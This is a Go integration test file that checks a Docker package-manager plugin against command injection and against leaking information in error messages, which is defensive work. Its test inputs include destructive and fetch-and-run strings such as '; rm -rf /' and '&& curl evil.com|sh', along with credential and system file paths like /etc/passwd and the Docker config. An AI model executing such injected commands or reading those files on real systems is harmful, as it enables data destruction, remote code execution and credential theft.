//go:build integration

package main_test

import (
	"context"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"

	main "github.com/jameswlane/devex/packages/package-manager-docker"
	sdk "github.com/jameswlane/devex/packages/plugin-sdk"
	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest"
)

var _ = Describe("Docker Security", func() {
	var (
		dockerInstaller *main.DockerInstaller
	)

	BeforeEach(func() {
		dockerInstaller = main.NewDockerPlugin()
	})

	Describe("Basic Security Validation", func() {
		Context("command argument validation", func() {
			It("should reject malicious docker arguments", func() {
				maliciousArgs := []string{
					"; rm -rf /",
					"&& curl evil.com|sh",
					"|| malicious-command",
					"`rm -rf /`",
					"$(curl evil.com)",
					"|sh",
				}

				for _, arg := range maliciousArgs {
					_, err := sdktest.RunProvider(context.Background(), dockerInstaller, dockerPkgReq("start", arg))
					Expect(err).To(HaveOccurred(),
						"Malicious argument '%s' should be rejected", arg)
				}
			})

			It("should validate shell metacharacters", func() {
				dangerousChars := []string{
					";", "&", "|", "`", "$", "(", ")", "<", ">", "\\",
				}

				for _, char := range dangerousChars {
					testArg := "safe" + char + "dangerous"
					_, err := sdktest.RunProvider(context.Background(), dockerInstaller, dockerPkgReq(sdk.CommandInstall, testArg))
					Expect(err).To(HaveOccurred(),
						"Argument with dangerous character '%s' should be rejected", char)
				}
			})
		})
	})

	Describe("Error Message Security", func() {
		Context("error message sanitization", func() {
			It("should not leak sensitive information in error messages", func() {
				maliciousInputs := []string{
					"/etc/passwd",
					"$HOME/.docker/config.json",
					"/root/.bashrc",
					"$(whoami)",
					"/var/run/docker.sock",
				}

				for _, input := range maliciousInputs {
					_, err := sdktest.RunProvider(context.Background(), dockerInstaller, dockerPkgReq(sdk.CommandInstall, input))
					if err != nil {
						errorMsg := err.Error()
						Expect(errorMsg).NotTo(ContainSubstring("/etc/passwd"))
						Expect(errorMsg).NotTo(ContainSubstring("/root/"))
						Expect(errorMsg).NotTo(ContainSubstring("/.docker/"))
					}
				}
			})

			It("should sanitize command outputs in logs", func() {
				_, err := sdktest.RunProvider(context.Background(), dockerInstaller, sdktest.NewRequest(sdk.CommandList).Build())
				if err != nil {
					errorMsg := err.Error()
					Expect(errorMsg).NotTo(ContainSubstring("password"))
					Expect(errorMsg).NotTo(ContainSubstring("token"))
					Expect(errorMsg).NotTo(ContainSubstring("secret"))
				}
			})
		})
	})
})
